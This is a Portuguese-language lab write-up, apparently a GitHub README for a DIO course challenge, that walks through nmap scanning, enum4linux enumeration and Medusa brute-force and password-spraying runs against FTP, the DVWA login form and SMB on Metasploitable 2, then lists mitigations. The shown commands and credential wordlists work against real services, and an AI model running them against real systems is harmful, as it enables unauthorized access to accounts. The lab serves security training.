# desafio-1-brute-force-kali-medusa-dio
Laboratório de Enumeração e Ataques de Força Bruta com Kali Linux e Medusa em Metasploitable 2 e DVWA (FTP, Web e SMB)

# 🛡️ Simulação de Ataques de Força Bruta com Kali Linux, Medusa, Metasploitable 2 e DVWA

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com o objetivo de implementar, documentar e compartilhar uma simulação de ataques de força bruta e *password spraying* em ambiente virtualizado controlado utilizando **Kali Linux** e **Medusa** contra **Metasploitable 2** e **DVWA**, cobrindo enumeração, validação de acesso e medidas de mitigação.

> ⚠️ **Aviso Legal:** Todos os testes, enumerações e ataques simulados descritos neste documento foram executados exclusivamente em ambiente virtualizado e isolado para fins educacionais e de prática defensiva.

---

## 🎯 Objetivos Atendidos no Desafio

- Compreender e simular ataques de força bruta e *password spraying* em diferentes serviços (**FTP**, formulário web **DVWA** e **SMB**);
- Utilizar **Kali Linux** e **Medusa** para testes e auditoria de segurança em laboratório controlado;
- Estruturar e documentar comandos, wordlists, saída de enumeração, resultados e validação de acessos de forma clara;
- Identificar riscos comuns e propor recomendações práticas de prevenção e mitigação;
- Compartilhar o projeto em um repositório público no **GitHub** com evidências (`images/`), listas e saídas (`wordlists/`) e documentação (`README.md`).

---

## 🖥️ Ambiente de Laboratório e Estrutura do Repositório

- **Virtualizador e Rede:** Oracle VirtualBox em rede isolada (`Rede Interna` / `Host-Only`)
- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 com aplicação **DVWA** (`192.168.1.11`)
- **Ferramentas Utilizadas:** `ping`, `nmap`, `ftp`, `enum4linux`, `medusa`, `smbclient`

Organização das pastas no repositório:

```text
├── images/          # Capturas de tela coletadas durante o laboratório
├── wordlists/       # Wordlists (.txt) e arquivos de saída da enumeração/spraying
└── README.md        # Relatório completo da prática e das mitigações
└── spraying em SMB com enumeração de usuários.
```

---

## ⚔️ 1ª Parte Prática – Enumeração e Ataque de Força Bruta no Serviço FTP

### 1. Verificação de conectividade com `ping`
Testamos se o host alvo (`192.168.1.11`) está ativo e alcançável na rede antes de iniciar a enumeração:

```bash
ping -c 3 192.168.1.11
```

### 2. Identificação de portas e serviços com `nmap`
Executamos o `nmap` com detecção de versão (`-sV`) nas portas principais (`21`, `22`, `80`, `445` e `139`) para mapear os serviços disponíveis:

```bash
nmap -sV -p 21,22,80,445,139 192.168.1.11
```

### 3. Teste de acesso ao serviço FTP
A partir da análise das portas abertas (como FTP na porta `21` e SSH na porta `22`), realizamos a tentativa inicial de conexão no serviço FTP do alvo:

```bash
ftp 192.168.1.11
```

### 4. Wordlists utilizadas para FTP
Arquivos de usuários (`users.txt`) e senhas comuns (`pass.txt`) usados na simulação:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### 5. Execução do ataque com o Medusa
Executamos o `medusa` informando o alvo (`-h`), os arquivos de usuários (`-U`) e senhas (`-P`), o módulo `ftp` (`-M ftp`) e 6 threads simultâneas (`-t 6`):

```bash
medusa -h 192.168.1.11 -U users.txt -P pass.txt -M ftp -t 6
```

- **Resultado e Validação:** Identificação de credencial válida (`msfadmin:msfadmin`) no serviço FTP.

---

## 🌐 2ª Parte Prática – Ataque de Força Bruta em Formulário Web (DVWA)

### 1. Wordlists para o formulário web
Listas de usuários (`users2.txt`) e senhas (`pass2.txt`) direcionadas ao formulário de autenticação do DVWA:

```bash
echo -e "admin\n1337\npablo\nsmithy" > users2.txt
echo -e "password\ncharley\nletmein\npassword" > pass2.txt
```

### 2. Automação das tentativas de login com o Medusa
Utilizamos o módulo `http` do `medusa` apontando para `/dvwa/login.php`, informando os parâmetros `username` e `password` do formulário e definindo a string de falha (`Login failed`):

```bash
medusa -h 192.168.1.11 -U users2.txt -P pass2.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

- **Resultado e Validação:** Automação das requisições HTTP contra a página de login do DVWA para avaliar as combinações da wordlist e observar respostas de autenticação.

---

## 📂 3ª Parte Prática – Enumeração de Usuários, Password Spraying em SMB e Validação de Acesso

### 1. Enumeração SMB e salvamento da saída
Antes de testar senhas em lote, executamos a enumeração no serviço SMB do alvo (`192.168.1.11`) para levantar informações de usuários, domínio e compartilhamentos, salvando a saída no arquivo `.txt` de registro da etapa:

```bash
enum4linux -a 192.168.1.11 | tee "spraying em SMB com enumeração de usuários.txt"
```

*(Caso tenha utilizado scripts SMB do Nmap para enumeração, o equivalente é `nmap --script smb-enum-users,smb-enum-shares -p 139,445 192.168.1.11`.)*

### 2. Wordlists para password spraying no SMB
Listas de usuários (`users3.txt`) e senhas (`password3.txt`) utilizadas para os testes de autenticação contra o SMB:

```bash
echo -e "user\nmsfadmin\nservice" > users3.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > password3.txt
```

### 3. Execução do Medusa no módulo `smbnt`
Rodamos o ataque contra o SMB com 2 threads por host (`-t 2`) e limite de 50 hosts (`-T 50`):

```bash
medusa -h 192.168.1.11 -U users3.txt -P password3.txt -M smbnt -t 2 -T 50
```

### 4. Validação dos compartilhamentos com `smbclient`
Com a credencial válida (`msfadmin`, senha `msfadmin`), validamos o acesso listando os compartilhamentos disponíveis no alvo:

```bash
smbclient -L //192.168.1.11 -U msfadmin
```

- **Resultado e Validação:** Registro da saída da enumeração em arquivo `.txt`, confirmação de credencial válida no SMB e listagem dos compartilhamentos acessíveis via `smbclient`.

---

## 🛡️ Recomendações de Mitigação e Prevenção

| Serviço / Vetor | Risco Identificado | Medidas de Prevenção |
| :--- | :--- | :--- |
| **Autenticação Geral** | Senhas fracas ou padrão e ausência de bloqueio contra tentativas repetidas | Exigir senhas fortes e únicas, adotar autenticação multifator (MFA) e configurar bloqueio temporário ou *backoff* após falhas sucessivas. |
| **FTP (Porta 21)** | Tráfego sem criptografia e tentativas repetidas de login sem bloqueio | Substituir o FTP por SFTP ou FTPS e aplicar bloqueio automático de IP (como Fail2Ban) após múltiplas tentativas falhas. |
| **Formulário Web (DVWA)** | Automação de tentativas de login sem limitação de requisições | Implementar *rate limiting*, CAPTCHA após falhas de autenticação, proteções anti-CSRF e monitoramento/bloqueio por WAF. |
| **SMB (Portas 139/445)** | Enumeração de usuários/compartilhamentos e *password spraying* | Desabilitar versões e serviços obsoletos, restringir enumeração anônima, aplicar princípio do menor privilégio e segmentar a rede via firewall. |

---

## 📚 Referências do Desafio

- **Ferramentas e Alvos:** Kali Linux, Medusa, Nmap, Enum4linux, Smbclient, Metasploitable 2 e DVWA (*Damn Vulnerable Web Application*)
- **Documentação e Apoio:** Manuais oficiais das ferramentas e guias de uso do GitHub e Markdown
